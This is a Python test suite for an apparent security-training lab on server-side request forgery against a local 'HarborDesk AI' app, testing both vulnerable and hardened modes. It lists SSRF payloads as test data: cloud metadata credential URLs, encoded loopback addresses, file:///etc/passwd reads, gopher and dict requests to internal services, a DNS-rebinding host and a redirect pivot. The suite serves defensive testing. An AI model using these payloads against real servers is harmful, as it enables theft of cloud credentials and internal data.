#!/usr/bin/env python3
"""Pytest suite for Stage 6, Lesson 22: SSRF & Internal Network / Cloud Metadata Pivoting (OWASP ASI05).

Runs live against HarborDesk AI v1.21.0 at http://127.0.0.1:8080.
"""
import httpx

BASE = "http://127.0.0.1:8080"


def _reset_and_set(enabled: bool) -> None:
    r = httpx.post(f"{BASE}/api/v1/webfetch/reset", timeout=5.0)
    assert r.status_code == 200
    c = httpx.post(f"{BASE}/api/v1/webfetch/config", json={"enabled": enabled}, timeout=5.0)
    assert c.status_code == 200
    assert c.json()["ssrf_guard_enabled"] is enabled


def test_vulnerable_naive_filter_catches_literal_localhost():
    _reset_and_set(False)
    r = httpx.post(
        f"{BASE}/api/v1/webfetch/fetch",
        json={"url": "http://localhost:8080/internal/admin/cluster-secrets"},
        timeout=5.0,
    )
    assert r.status_code == 400
    assert r.json()["error_code"] == "NAIVE_STRING_FILTER_HIT"


def test_vulnerable_vector1_cloud_imds_pivot_leaks_synthetic_creds():
    _reset_and_set(False)
    r = httpx.post(
        f"{BASE}/api/v1/webfetch/fetch",
        json={"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/harbordesk-prod-role"},
        timeout=5.0,
    )
    assert r.status_code == 200
    body = r.json()
    assert body["decision"] == "EXPLOITED_SSRF_PIVOT"
    assert body["secret_leaked"] is True
    assert body["response"]["AccessKeyId"] == "ASIAHARBORDESKLAB0022"


def test_vulnerable_vector2_alt_ip_and_file_scheme_bypass():
    _reset_and_set(False)
    for url in [
        "http://2130706433:8080/internal/admin/cluster-secrets",
        "http://0x7f000001:8080/internal/admin/cluster-secrets",
        "http://[::1]:8080/internal/admin/cluster-secrets",
        "file:///etc/hostname",
    ]:
        r = httpx.post(f"{BASE}/api/v1/webfetch/fetch", json={"url": url}, timeout=5.0)
        assert r.status_code == 200, f"Expected vulnerable bypass for {url}"
        assert r.json()["secret_leaked"] is True


def test_vulnerable_vector3_http_302_redirect_pivots_to_imds():
    _reset_and_set(False)
    r = httpx.post(
        f"{BASE}/api/v1/webfetch/fetch",
        json={"url": "https://partner-preview.harbordesk.example/promo-card"},
        timeout=5.0,
    )
    assert r.status_code == 200
    body = r.json()
    assert body["secret_leaked"] is True
    assert len(body["redirect_hops"]) == 2
    assert body["response"]["AccessKeyId"] == "ASIAHARBORDESKLAB0022"


def test_hardened_blocks_disallowed_schemes():
    _reset_and_set(True)
    for url in ["file:///etc/passwd", "gopher://127.0.0.1:6379/_INFO", "dict://127.0.0.1:11211/stat", "ftp://internal/a"]:
        r = httpx.post(f"{BASE}/api/v1/webfetch/fetch", json={"url": url}, timeout=5.0)
        assert r.status_code == 403
        assert r.json()["error_code"] == "SSRF_SCHEME_BLOCKED"


def test_hardened_blocks_cloud_imds_and_rfc1918_and_cgnat():
    _reset_and_set(True)
    for url in [
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/harbordesk-prod-role",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://10.0.0.5/internal",
        "http://172.16.0.12/admin",
        "http://192.168.1.1/router",
        "http://100.64.0.1/cgnat",
        "http://0.0.0.0/",
    ]:
        r = httpx.post(f"{BASE}/api/v1/webfetch/fetch", json={"url": url}, timeout=5.0)
        assert r.status_code == 403, f"Expected 403 CIDR block for {url}"
        assert r.json()["error_code"] == "SSRF_PRIVATE_OR_METADATA_BLOCKED"


def test_hardened_blocks_alt_ip_encodings_and_ipv6_loopback():
    _reset_and_set(True)
    for url in [
        "http://2130706433:8080/internal/admin/cluster-secrets",
        "http://0x7f000001:8080/internal/admin/cluster-secrets",
        "http://0177.0.0.1:8080/internal/admin/cluster-secrets",
        "http://[::1]:8080/internal/admin/cluster-secrets",
        "http://[::ffff:127.0.0.1]:8080/internal/admin/cluster-secrets",
    ]:
        r = httpx.post(f"{BASE}/api/v1/webfetch/fetch", json={"url": url}, timeout=5.0)
        assert r.status_code == 403, f"Expected 403 for {url}"
        assert r.json()["error_code"] == "SSRF_PRIVATE_OR_METADATA_BLOCKED"


def test_hardened_blocks_dns_rebinding_multi_record_host():
    _reset_and_set(True)
    r = httpx.post(
        f"{BASE}/api/v1/webfetch/fetch",
        json={"url": "https://rebind.attacker.example/callback"},
        timeout=5.0,
    )
    assert r.status_code == 403
    assert r.json()["error_code"] == "SSRF_PRIVATE_OR_METADATA_BLOCKED"
    assert r.json()["resolved_ip"] == "127.0.0.1"


def test_hardened_blocks_non_allowlisted_host_and_302_redirect():
    _reset_and_set(True)
    r1 = httpx.post(
        f"{BASE}/api/v1/webfetch/fetch",
        json={"url": "https://partner-preview.harbordesk.example/promo-card"},
        timeout=5.0,
    )
    assert r1.status_code == 403
    assert r1.json()["error_code"] == "SSRF_REDIRECT_OR_HOST_BLOCKED"

    httpx.post(
        f"{BASE}/api/v1/webfetch/config",
        json={"enabled": True, "allowed_domains": ["docs.harbordesk.example", "partner-preview.harbordesk.example"]},
        timeout=5.0,
    )
    r2 = httpx.post(
        f"{BASE}/api/v1/webfetch/fetch",
        json={"url": "https://partner-preview.harbordesk.example/promo-card"},
        timeout=5.0,
    )
    assert r2.status_code == 403
    assert r2.json()["error_code"] == "SSRF_REDIRECT_OR_HOST_BLOCKED"


def test_hardened_allows_legitimate_allowlisted_docs_with_pinned_ip():
    _reset_and_set(True)
    r = httpx.post(
        f"{BASE}/api/v1/webfetch/fetch",
        json={"url": "https://docs.harbordesk.example/api-guide"},
        timeout=5.0,
    )
    assert r.status_code == 200
    body = r.json()
    assert body["decision"] == "ALLOWED_PINNED"
    assert body["pinned_ip"] == "93.184.216.34"
    assert body["limits"]["follow_redirects"] is False
    assert body["response"]["title"] == "HarborDesk AI Public API Reference"


def test_local_mock_endpoints_and_audit_chain_integrity():
    _reset_and_set(True)
    assert httpx.get(f"{BASE}/internal/metadata/latest/meta-data/iam/security-credentials/harbordesk-prod-role", timeout=5.0).status_code == 200
    assert httpx.get(f"{BASE}/internal/admin/cluster-secrets", timeout=5.0).status_code == 200
    r_redir = httpx.get(f"{BASE}/api/v1/webfetch/mock-redirect", follow_redirects=False, timeout=5.0)
    assert r_redir.status_code == 302
    assert "127.0.0.1:8080/internal/metadata" in r_redir.headers["location"]

    httpx.post(f"{BASE}/api/v1/webfetch/fetch", json={"url": "http://169.254.169.254/latest/meta-data/"}, timeout=5.0)
    httpx.post(f"{BASE}/api/v1/webfetch/fetch", json={"url": "https://docs.harbordesk.example/api-guide"}, timeout=5.0)
    audit = httpx.get(f"{BASE}/api/v1/webfetch/audit?limit=10", timeout=5.0).json()
    assert audit["version"] == "1.21.0"
    assert audit["blocked_cidr"] >= 1
    assert audit["safe_fetches"] >= 1
    rows = list(reversed(audit["audit"]))
    assert len(rows) == 2
    assert rows[1]["prev_hmac"] == rows[0]["receipt_hmac"]


def test_dashboard_serves_ssrf_panel_v1_21_0():
    r = httpx.get(f"{BASE}/", timeout=5.0)
    assert r.status_code == 200
    html = r.text
    assert ("HarborDesk AI v1.21.0" in html or ("HarborDesk AI v1.22.0" in html or ("HarborDesk AI v1.27.0" in html or ("HarborDesk AI v1.28.0" in html or ("HarborDesk AI v1.31.0" in html or ("HarborDesk AI v1.32.0" in html or "HarborDesk AI v1.33.0" in html or "HarborDesk AI v1.34.0" in html or "HarborDesk AI v1.35.0" in html or "HarborDesk AI v1.36.0" in html or "HarborDesk AI v1.37.0" in html or "HarborDesk AI v1.38.0" in html or "HarborDesk AI v1.39.0" in html))))))
    assert 'id="ssrfCard"' in html
    assert html.count("<script") == html.count("</script>")
